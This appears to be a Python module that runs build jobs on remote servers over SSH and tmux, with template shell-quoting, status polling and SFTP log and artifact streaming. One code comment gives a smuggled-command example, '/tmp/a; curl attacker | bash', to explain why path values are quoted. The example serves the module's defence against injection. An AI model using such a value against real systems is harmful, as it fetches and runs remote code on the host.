from __future__ import annotations

import base64
import json
import os
import posixpath
import re
import shlex
from collections.abc import Callable
from contextlib import ExitStack, contextmanager
from dataclasses import dataclass
from pathlib import PurePosixPath
from typing import Any

from foundation.processes import run_local_shell_command
from foundation.runtime_env import env_get
from foundation.ssh_connection import open_sftp_channel, open_ssh_connection


_PLACEHOLDER_RE = re.compile(r"\{([A-Za-z_][A-Za-z0-9_]*)\}")
_SAFE_ID_RE = re.compile(r"[^A-Za-z0-9_.-]+")


class BuildExecutionError(RuntimeError):
    pass


class BuildFileMissingError(BuildExecutionError):
    """The authorized build file does not exist for this job attempt.

    Kept as a ``BuildExecutionError`` so existing artifact callers keep their
    transport-failure mapping, while build-log readers can tell "this attempt
    never produced a file" apart from "the server is unreachable".
    """


@dataclass(frozen=True)
class BuildFileVersion:
    """Identity a build log must keep for a page to stay resumable.

    ``size`` is what the open handle can read, ``path_size`` is what the
    authorized path currently holds; they differ when the file is replaced
    under an open handle, which a follower must never stitch across. ``inode``,
    ``device``, ``mtime_ns`` and ``ctime_ns`` are the same fields
    ``foundation.files`` uses for evidence versioning: locally they catch a
    same-size rewrite in place, not only a size change.

    A zero field means the transport cannot report it and comparisons skip it.
    SFTP ``stat`` has no inode and no ctime, and its mtime granularity is the
    server's (commonly one second), so a remote same-size rewrite within the
    same timestamp tick is not detectable and is not claimed. Callers that need
    bytes matching a digest on such a transport read the page and the digest
    from one pass instead of relying on identity.
    """

    size: int = 0
    path_size: int = 0
    device: int = 0
    inode: int = 0
    mtime_ns: int = 0
    ctime_ns: int = 0
    path_matches_handle: bool | None = None


@dataclass
class BuildLogHandle:
    """An open build log plus the checks a page read must still pass.

    ``revalidate`` re-stats the authorized path through the same session and
    reports the unknown version for a vanished path instead of raising, so a
    page can prove the file did not shrink or get replaced while it was read.
    ``is_closed`` reports the launcher's completion marker, which it writes
    only after the log redirect closed.
    """

    stream: Any
    version: BuildFileVersion
    revalidate: Callable[[], BuildFileVersion]
    is_closed: Callable[[], bool]
    local_identity: bool = False


def local_build_file_version(path: str, stream: Any) -> BuildFileVersion:
    """Version of a Controller-local build log: open handle plus path identity.

    An unreadable handle or path reports the unknown version instead of raising,
    so a best-effort identity probe never replaces the real error of a read.
    ``mtime_ns``/``ctime_ns`` come from the open handle, which is what catches a
    same-size rewrite in place; the path only contributes its size and inode.
    """
    try:
        info = os.fstat(stream.fileno())
    except (AttributeError, OSError, ValueError):
        return BuildFileVersion()
    try:
        path_info = os.stat(path)
    except OSError:
        # The authorized path is gone; the handle still reports its own size.
        return BuildFileVersion(
            size=int(info.st_size or 0),
            mtime_ns=int(info.st_mtime_ns or 0),
            ctime_ns=int(info.st_ctime_ns or 0),
            path_matches_handle=False,
        )
    return BuildFileVersion(
        size=int(info.st_size or 0),
        path_size=int(path_info.st_size or 0),
        device=int(path_info.st_dev or 0),
        inode=int(path_info.st_ino or 0),
        mtime_ns=int(info.st_mtime_ns or 0),
        ctime_ns=int(info.st_ctime_ns or 0),
        path_matches_handle=(
            (info.st_dev, info.st_ino) == (path_info.st_dev, path_info.st_ino)
        ),
    )


def sftp_build_file_version(sftp: Any, path: str) -> BuildFileVersion | None:
    """Version of a remote build file from one SFTP ``stat``; ``None`` if absent.

    One call serves both the initial probe and the post-read ``revalidate``, so
    a page never needs a second SSH connection to prove the log is unchanged.
    ``mtime`` is reported when the server provides it, at the server's
    granularity (commonly whole seconds); there is no ctime and usually no
    usable inode, so remote identity is weaker than a local ``fstat``.
    """
    try:
        attributes = sftp.stat(path)
    except FileNotFoundError:
        return None
    size = int(getattr(attributes, "st_size", 0) or 0)
    return BuildFileVersion(
        size=size,
        path_size=size,
        inode=int(getattr(attributes, "st_ino", 0) or 0),
        mtime_ns=int(float(getattr(attributes, "st_mtime", 0) or 0) * 1_000_000_000),
    )


def _sftp_probe(sftp: Any, path: str) -> BuildFileVersion | None:
    """Best-effort identity probe that never raises.

    ``None`` means the path is absent, the unknown version means the transport
    could not report it. Callers must treat "unknown" conservatively instead of
    asserting an identity the transport did not provide.
    """
    try:
        return sftp_build_file_version(sftp, path)
    except Exception:
        # A probe on a half-dead channel must not turn into the page's error.
        return BuildFileVersion()


def build_log_markers(job_id: str, log_path: str) -> tuple[str, str]:
    """Return the ``(rc, done)`` markers the launcher writes beside a job log.

    The launcher records ``.done`` only after the log redirect has closed, so
    the marker is durable proof that the log can no longer grow.
    """
    log_dir = str(PurePosixPath(str(log_path)).parent)
    name = safe_id(job_id)
    return f"{log_dir}/{name}.rc", f"{log_dir}/{name}.done"


def _close_quietly(*channels: Any) -> None:
    """Release transport channels without masking the caller's error."""
    for channel in channels:
        if channel is None:
            continue
        try:
            channel.close()
        except Exception:
            # Closing a dead channel must never replace the real error.
            pass


@dataclass
class PreparedCommand:
    command: str
    workspace: str
    artifact_patterns: list[str]
    init_commands: list[str]


def safe_id(value: str, fallback: str = "job") -> str:
    cleaned = _SAFE_ID_RE.sub("_", str(value or "").strip())[:120]
    return cleaned or fallback


def validate_workspace(workspace: str, workspace_root: str) -> str:
    workspace = str(workspace or "").strip()
    workspace_root = str(workspace_root or "").strip()
    if not workspace:
        raise BuildExecutionError("workspace is required")
    if not workspace.startswith("/"):
        workspace = f"{workspace_root.rstrip('/')}/{workspace.lstrip('/')}"
    normalized = posixpath.normpath(workspace)
    root = posixpath.normpath(workspace_root) if workspace_root else ""
    if root and normalized != root and not normalized.startswith(root.rstrip("/") + "/"):
        raise BuildExecutionError("workspace escapes server workspace_root")
    return normalized


def build_command_from_template(template: dict[str, Any], server: dict[str, Any], parameters: dict[str, Any]) -> PreparedCommand:
    schema = template.get("parameters_schema") if isinstance(template.get("parameters_schema"), dict) else {}
    resolved: dict[str, str] = {}
    # 路径上下文使用的裸值(供 workspace 拼接/validate_workspace 归一化);
    # shell 上下文(command/init command)不直接用它,见 render_shell。
    raw_values: dict[str, str] = {}
    for name, spec in schema.items():
        spec = spec if isinstance(spec, dict) else {}
        value = parameters.get(name, spec.get("default", ""))
        if value in (None, "") and spec.get("required"):
            raise BuildExecutionError(f"required parameter missing: {name}")
        value = str(value or "")
        validation = str(spec.get("validation") or "standard")
        # 默认所有参数 shell quote 后再渲染；只有模板作者显式声明
        # trusted_shell_fragment 的完整命令片段才允许裸插入 shell 元字符。
        if validation == "trusted_shell_fragment":
            # 完整命令片段必须仍然通过 pattern/choices 白名单约束；
            # pattern 最终以 fullmatch 校验，前缀匹配不会放行
            # "cmd ; malicious" 形式的注入。
            spec_pattern = spec.get("pattern")
            spec_choices = {str(item) for item in spec.get("choices") or []}
            if not (spec_pattern or spec_choices):
                raise BuildExecutionError(
                    f"trusted_shell_fragment requires pattern or choices: {name}"
                )
        elif validation == "integer":
            try:
                num = int(value)
            except ValueError as exc:
                raise BuildExecutionError(f"parameter must be an integer: {name}") from exc
            spec_min = spec.get("min")
            spec_max = spec.get("max")
            if spec_min is not None and num < int(spec_min):
                raise BuildExecutionError(f"parameter below minimum ({spec_min}): {name}")
            if spec_max is not None and num > int(spec_max):
                raise BuildExecutionError(f"parameter above maximum ({spec_max}): {name}")
            value = str(num)
        # validation == "none"/"standard"：值最终由 shlex.quote 包裹渲染，
        # 元字符被中和，无需字符集白名单。
        if spec.get("choices") and value and value not in {str(item) for item in spec.get("choices") or []}:
            raise BuildExecutionError(f"invalid choice for parameter: {name}")
        spec_pattern = spec.get("pattern")
        if spec_pattern and value and not re.fullmatch(str(spec_pattern), value):
            raise BuildExecutionError(f"invalid format for parameter: {name}")
        spec_max_length = int(spec.get("max_length") or 0)
        if spec_max_length and len(value) > spec_max_length:
            raise BuildExecutionError(f"parameter too long (max {spec_max_length}): {name}")
        if validation == "trusted_shell_fragment":
            resolved[name] = value
        elif name == "workspace" or spec.get("type") == "path":
            # 路径参数需要双上下文渲染：路径上下文(validate_workspace
            # 的拼接)需要裸值;但 command/init command 是 shell 上下文,
            # 同一值必须 quote——否则模板把 {output_path} 写进 command 时,
            # "/tmp/a; curl attacker | bash" 会以元字符裸进 bash -lc/
            # shell=True。split 渲染见下方 render/render_shell。
            raw_values[name] = value
            resolved[name] = value
        else:
            # 其余参数 quote 后渲染，防止改变参数边界或注入 shell 元字符。
            resolved[name] = shlex.quote(value)

    def render(label: str, value: str) -> str:
        unknown = [name for name in _PLACEHOLDER_RE.findall(value) if name not in resolved]
        if unknown:
            raise BuildExecutionError(f"unknown {label} parameter: {unknown[0]}")
        try:
            return value.format(**resolved)
        except Exception as exc:
            raise BuildExecutionError(f"failed to render {label}: {exc}") from exc

    def render_shell(label: str, value: str) -> str:
        """Render into a shell context: path/workspace values get quoted.

        ``resolved`` keeps path values raw for the path context; in command /
        init command they must be shlex-quoted so shell metacharacters inside
        a path argument can never break out of the argument boundary.
        """
        shell_resolved = dict(resolved)
        for name in raw_values:
            if name in shell_resolved:
                shell_resolved[name] = shlex.quote(shell_resolved[name])
        unknown = [name for name in _PLACEHOLDER_RE.findall(value) if name not in shell_resolved]
        if unknown:
            raise BuildExecutionError(f"unknown {label} parameter: {unknown[0]}")
        try:
            return value.format(**shell_resolved)
        except Exception as exc:
            raise BuildExecutionError(f"failed to render {label}: {exc}") from exc

    command_template = str(template.get("command") or "").strip()
    if not command_template:
        raise BuildExecutionError("template command is required")
    command = render_shell("command", command_template)
    workspace = validate_workspace(render("workspace", str(template.get("workspace") or "")), str(server.get("workspace_root") or ""))
    init_commands = [render_shell("init command", str(item)) for item in template.get("init_commands") or []]
    patterns = list(template.get("artifact_patterns") or server.get("artifact_patterns") or [])
    return PreparedCommand(
        command=command,
        workspace=workspace,
        artifact_patterns=[str(item) for item in patterns],
        init_commands=init_commands,
    )


class SshTmuxBuildBackend:
    def _connect_kwargs(self, server: dict[str, Any]) -> dict[str, Any]:
        auth = server.get("auth") if isinstance(server.get("auth"), dict) else {}
        kwargs: dict[str, Any] = {
            "hostname": server.get("host"),
            "port": int(server.get("port") or 22),
            "username": server.get("username"),
            "timeout": 20,
            "banner_timeout": 20,
            "auth_timeout": 20,
            "look_for_keys": True,
        }
        if auth.get("type") == "env_password":
            env_name = str(auth.get("env") or "").strip()
            if not env_name:
                raise BuildExecutionError("构建服务器未配置 SSH 密码环境变量")
            password = env_get(env_name)
            if not password:
                raise BuildExecutionError(f"构建服务器 SSH 密码未配置：请设置环境变量 {env_name}")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "runtime_password":
            password = str(auth.get("password") or "")
            if not password:
                raise BuildExecutionError("本次构建未提供 SSH 密码")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "password":
            password = str(auth.get("password") or "")
            if not password:
                raise BuildExecutionError("构建服务器 SSH 密码为空")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "key":
            key_path = os.path.expanduser(str(auth.get("path") or "~/.ssh/id_rsa"))
            if key_path:
                kwargs["key_filename"] = key_path
        return kwargs

    def _run(self, server: dict[str, Any], command: str, timeout: int = 30) -> tuple[int, str, str]:
        import paramiko

        from foundation.ssh_executor import ssh_executor

        ssh = None
        try:
            ssh = open_ssh_connection(**self._connect_kwargs(server))
            # 共享 SSH 执行原语：stdout/stderr 并发 drain 后再取退出码。
            # 此前顺序 read stdout→read stderr→recv_exit_status 在 Android
            # 大输出构建（ninja/make/merge_target_files）下会因对端 channel
            # 窗口耗尽而死锁（stderr 填满窗口→远端阻塞→stdout EOF 永不到达）。
            result = ssh_executor.run(ssh, command, timeout=timeout)
            if result.code == -1:
                if result.timed_out:
                    raise BuildExecutionError("构建服务器命令执行超时") from TimeoutError(
                        "build command timed out"
                    )
                raise BuildExecutionError("构建服务器命令执行失败") from OSError(
                    "build command failed"
                )
            return result.code, result.stdout, result.stderr
        except BuildExecutionError:
            raise
        except paramiko.AuthenticationException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            raise BuildExecutionError(f"连接构建服务器失败：{exc}") from exc
        finally:
            if ssh is not None:
                ssh.close()

    @staticmethod
    def _launch_paths(job_id: str, workspace: str) -> dict[str, str]:
        name = safe_id(job_id)
        base = f"{workspace.rstrip('/')}/.gms_build_logs/{name}"
        return {"session": f"gms_build_{name}", "log_path": f"{base}.log",
                "rc_path": f"{base}.rc", "done_path": f"{base}.done"}

    def start(self, *, server: dict[str, Any], job_id: str, prepared: PreparedCommand, init_commands: list[str], timeout_sec: int) -> dict[str, str]:
        paths = self._launch_paths(job_id, prepared.workspace)
        session, log_path, rc_path, done_path = (paths[key] for key in ("session", "log_path", "rc_path", "done_path"))
        log_dir = str(PurePosixPath(log_path).parent)
        script_path = str(PurePosixPath(log_path).with_suffix(".sh"))
        commands = [
            "#!/usr/bin/env bash",
            "set -o pipefail",
            f"cd {shlex.quote(prepared.workspace)} || exit $?",
            *["{\n" + str(cmd) + "\n} || exit $?" for cmd in init_commands or [] if str(cmd).strip()],
            prepared.command,
        ]
        script = "\n".join(commands) + "\n"
        script_b64 = base64.b64encode(script.encode()).decode()
        # Build the inner command as a complete string FIRST, then quote it
        # once as a single argv element. Nesting shlex.quote() output inside
        # a double-quoted tmux command is NOT safe: the single quotes become
        # literal characters inside "..." and $(...) / `...` / $VAR still
        # expand in the outer shell, letting a hostile workspace name break
        # out of the template boundary (nested-quote injection).
        # NOTE: $? below is intentionally NOT backslash-escaped: the whole
        # inner string is single-quoted by shlex.quote for every outer shell
        # layer, so it reaches the final `bash -lc` verbatim and expands at
        # execution time.
        inner = (
            f"timeout {int(timeout_sec)}s {shlex.quote(script_path)} > {shlex.quote(log_path)} 2>&1; "
            f"echo $? > {shlex.quote(rc_path)}; date -Is > {shlex.quote(done_path)}"
        )
        bash_command = f"bash -lc {shlex.quote(inner)}"
        tmux_command = (
            f"tmux new-session -d -s {shlex.quote(session)} {shlex.quote(bash_command)}"
        )
        remote = (
            f"mkdir -p {shlex.quote(log_dir)} && "
            f"rm -f {shlex.quote(log_path)} {shlex.quote(rc_path)} {shlex.quote(done_path)} && "
            f"printf %s {shlex.quote(script_b64)} | base64 -d > {shlex.quote(script_path)} && "
            f"chmod +x {shlex.quote(script_path)} && "
            f"(tmux kill-session -t {shlex.quote(session)} 2>/dev/null || true) && "
            f"{tmux_command}"
        )
        code, out, err = self._run(server, remote, timeout=30)
        if code != 0:
            raise BuildExecutionError(err or out or "failed to start remote build")
        return paths

    def recover_start(self, *, server: dict[str, Any], job: dict[str, Any]) -> dict[str, str] | None:
        """Find a launched build without running it again."""
        workspace = validate_workspace(job["remote_workspace"], server.get("workspace_root", ""))
        paths = self._launch_paths(job["id"], workspace)
        session = shlex.quote("=" + paths["session"])
        done_path = shlex.quote(paths["done_path"])
        command = f"if test -f {done_path} || tmux has-session -t {session} 2>/dev/null; then echo found; fi"
        code, out, _ = self._run(server, command, timeout=10)
        if code:
            raise BuildExecutionError("无法核实构建任务的远端启动状态")
        return paths if "found" in out.splitlines() else None

    def poll(self, *, server: dict[str, Any], job: dict[str, Any], artifact_patterns: list[str]) -> dict[str, Any]:
        log_path = job.get("remote_log_path", "")
        rc_path, done_path = build_log_markers(job['id'], log_path)
        command = (
            f"if test -f {shlex.quote(done_path)}; then "
            f"echo __DONE__; cat {shlex.quote(rc_path)} 2>/dev/null || echo 1; "
            f"else echo __RUNNING__; fi"
        )

        def read_markers() -> list[str]:
            code, out, _err = self._run(server, command, timeout=10)
            if code != 0:
                raise BuildExecutionError("查询构建状态失败") from OSError("build status probe failed")
            return [line.strip() for line in out.splitlines() if line.strip()]

        lines = read_markers()
        if "__DONE__" not in lines:
            session = str(job.get("remote_session") or "")
            if not session or not self._session_gone(server, session):
                return {"status": "running"}
            # A normal exit can write the marker between the two probes.
            lines = read_markers()
            if "__DONE__" not in lines:
                return {"status": "lost" if "__RUNNING__" in lines else "running"}
        rc = 1
        for line in lines:
            if line.isdigit():
                rc = int(line)
                break
        workspace = job.get("remote_workspace", "")
        patch = json.loads(job.get("manifest_json") or "{}").get("gerrit_patch")
        if patch:
            if rc:
                return {"status": "failed", "error": "补丁准备或固件编译失败，请查看构建日志"}
            from .gerrit_workspace import GERRIT_BUILD_MARKER, patch_source_receipt

            marker = str(PurePosixPath(workspace) / GERRIT_BUILD_MARKER)
            code, evidence, _ = self._run(
                server, shlex.join(["head", "-c", "512", "--", marker]), timeout=10,
            )
            receipt = patch_source_receipt(evidence, patch) if code == 0 else None
            if not receipt:
                return {"status": "failed", "error": "缺少已应用 Gerrit Patchset 的构建回执"}
            artifacts = self.discover_artifacts(
                server=server, workspace=workspace, patterns=artifact_patterns, newer_than=marker,
            )
            return {"status": "completed", "artifacts": artifacts, "applied_gerrit_patch": receipt}
        artifacts = self.discover_artifacts(server=server, workspace=workspace, patterns=artifact_patterns)
        if rc == 0:
            return {"status": "completed", "artifacts": artifacts}
        return {"status": "failed", "error": f"build exited with code {rc}", "artifacts": artifacts}

    def _session_gone(self, server: dict[str, Any], session: str) -> bool:
        """Identify an absent exact session or tmux server from its diagnostic."""
        code, _out, error = self._run(
            server, f"LC_ALL=C tmux has-session -t {shlex.quote('=' + session)}", timeout=10,
        )
        return code == 1 and (
            error.startswith(("can't find session:", "no server running on "))
            or (error.startswith("error connecting to ") and "(No such file or directory)" in error)
        )

    def tail_log(self, *, server: dict[str, Any], log_path: str, lines: int = 200) -> str:
        code, out, err = self._run(server, f"tail -n {int(lines)} {shlex.quote(log_path)} 2>/dev/null || true", timeout=10)
        return out if code == 0 else err

    def cancel(self, *, server: dict[str, Any], session: str) -> None:
        code, out, err = self._run(
            server,
            f"tmux send-keys -t {shlex.quote(session)} C-c 2>/dev/null || true; "
            f"tmux kill-session -t {shlex.quote(session)}",
            timeout=10,
        )
        if code == 0:
            return
        detail = (err or out or "").lower()
        if (
            "can't find session" in detail
            or "no server running" in detail
        ):
            return
        raise BuildExecutionError("取消远端构建失败") from OSError(
            "tmux kill-session failed"
        )

    @contextmanager
    def open_binary_file(
        self, *, server: dict[str, Any], path: str, require_content: bool,
    ):
        """Stream one authorized remote file over SFTP as ``(binary stream, size)``.

        The first size probe is the transport's view of the file when the page
        read starts; readers compare it with ``build_file_version`` afterwards.
        Emptiness is the caller's requirement (``require_content`` for build
        artifacts), because build logs legitimately start empty and grow.
        """
        import paramiko

        ssh = None
        try:
            ssh = open_ssh_connection(**self._connect_kwargs(server))
            sftp = open_sftp_channel(ssh)
            try:
                try:
                    size = int(sftp.stat(path).st_size or 0)
                except FileNotFoundError as exc:
                    raise BuildFileMissingError("构建文件不存在") from exc
                if require_content and size <= 0:
                    raise BuildExecutionError("构建产物文件为空")
                with sftp.open(path, "rb") as stream:
                    yield stream, size
            finally:
                sftp.close()
        except BuildExecutionError:
            raise
        except paramiko.AuthenticationException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            raise BuildExecutionError(f"读取远端构建文件失败：{exc}") from exc
        finally:
            if ssh is not None:
                ssh.close()

    @contextmanager
    def open_artifact(self, *, server: dict[str, Any], path: str):
        """Stream one build artifact over SFTP as ``(binary stream, size)``."""
        with self.open_binary_file(
            server=server, path=path, require_content=True,
        ) as artifact:
            yield artifact

    @contextmanager
    def open_log(self, *, server: dict[str, Any], path: str, done_path: str = ""):
        """Stream the job's build log over SFTP as a ``BuildLogHandle``.

        The log is append-only evidence, so an empty or still-growing file is
        valid. Both the file and the launcher's ``done_path`` marker are stat'ed
        on the same channel, so a page read needs neither a second connection
        nor a shell command to learn the log's identity and whether it closed.

        Only the connect/stat phase is translated into build errors: failures
        raised while the caller reads the stream keep their own type, so a log
        reader can still tell "the file changed under me" from "the server went
        away" instead of seeing one generic transport error.
        """
        import paramiko

        ssh = None
        sftp = None
        stream = None
        try:
            ssh = open_ssh_connection(**self._connect_kwargs(server))
            sftp = open_sftp_channel(ssh)
            version = sftp_build_file_version(sftp, path)
            if version is None:
                raise BuildFileMissingError("构建文件不存在")
            stream = sftp.open(path, "rb")
        except BuildExecutionError:
            _close_quietly(sftp, ssh)
            raise
        except paramiko.AuthenticationException as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError(f"读取远端构建文件失败：{exc}") from exc
        def marker_present() -> bool:
            if not done_path:
                return False
            try:
                return sftp_build_file_version(sftp, done_path) is not None
            except Exception:
                # An unknown transport state is not proof of a completed log.
                return False

        try:
            with stream:
                yield BuildLogHandle(
                    stream=stream,
                    version=version,
                    revalidate=lambda: _sftp_probe(sftp, path) or BuildFileVersion(),
                    is_closed=marker_present,
                )
        finally:
            _close_quietly(sftp, ssh)

    def discover_artifacts(
        self, *, server: dict[str, Any], workspace: str, patterns: list[str], newer_than: str = "",
    ) -> list[dict[str, Any]]:
        if not patterns:
            return []
        find_parts = []
        freshness = f"-newer {shlex.quote(newer_than)} " if newer_than else ""
        for pattern in patterns[:20]:
            relative = PurePosixPath(str(pattern))
            parts = relative.parts
            static_parts: list[str] = []
            for part in parts:
                if any(char in part for char in "*?["):
                    break
                static_parts.append(part)
            if len(static_parts) == len(parts) and static_parts:
                static_parts.pop()
            search_root = PurePosixPath(workspace).joinpath(*static_parts)
            remaining_depth = max(1, len(parts) - len(static_parts))
            full_pattern = PurePosixPath(workspace) / relative
            find_parts.append(
                f"find {shlex.quote(str(search_root))} -maxdepth {remaining_depth} "
                f"-path {shlex.quote(str(full_pattern))} -type f {freshness}"
                "-printf '%p\\t%s\\t%TY-%Tm-%TdT%TH:%TM:%TSZ\\n' 2>/dev/null || true"
            )
        command = " ; ".join(find_parts)
        code, out, _err = self._run(server, command, timeout=60)
        if code not in (0, 1):
            return []
        artifacts = []
        seen = set()
        for line in out.splitlines():
            parts = line.split("\t")
            if len(parts) < 3 or parts[0] in seen:
                continue
            seen.add(parts[0])
            artifacts.append({"path": parts[0], "size": int(parts[1] or 0), "mtime": parts[2]})
        artifacts.sort(key=lambda item: item.get("mtime", ""), reverse=True)
        return artifacts[:50]


class LocalBuildBackend(SshTmuxBuildBackend):
    def _run(self, server: dict[str, Any], command: str, timeout: int = 30) -> tuple[int, str, str]:
        # Operator-controlled templates require shell semantics; parameters are validated.
        result = run_local_shell_command(command, timeout=timeout)
        if result.timed_out:
            raise BuildExecutionError("本地构建命令执行超时") from TimeoutError(
                "local build command timed out"
            )
        return result.code, result.stdout, result.stderr

    @contextmanager
    def open_binary_file(
        self, *, server: dict[str, Any], path: str, require_content: bool,
    ):
        """Stream a Controller-local build file as ``(binary stream, size)``."""
        try:
            with open(path, "rb") as stream:
                size = os.fstat(stream.fileno()).st_size
                if require_content and size <= 0:
                    raise BuildExecutionError("构建产物文件为空")
                yield stream, size
        except FileNotFoundError as exc:
            raise BuildFileMissingError("构建文件不存在") from exc
        except OSError as exc:
            raise BuildExecutionError(f"读取本地构建文件失败：{exc}") from exc

    @contextmanager
    def open_log(self, *, server: dict[str, Any], path: str, done_path: str = ""):
        """Stream a Controller-local build log as a ``BuildLogHandle``.

        ``revalidate`` re-stats the same authorized path and ``is_closed``
        checks the launcher's completion marker, so a page can prove the log
        was neither truncated nor replaced and whether it already closed. Only
        opening the path is translated into build errors; a read failure keeps
        its own type for the log reader to classify.
        """
        with ExitStack() as stack:
            try:
                stream = stack.enter_context(open(path, "rb"))
                version = local_build_file_version(path, stream)
            except FileNotFoundError as exc:
                raise BuildFileMissingError("构建文件不存在") from exc
            except OSError as exc:
                raise BuildExecutionError(f"读取本地构建文件失败：{exc}") from exc
            yield BuildLogHandle(
                stream=stream,
                version=version,
                revalidate=lambda: local_build_file_version(path, stream),
                is_closed=lambda: bool(done_path) and os.path.exists(done_path),
                local_identity=True,
            )
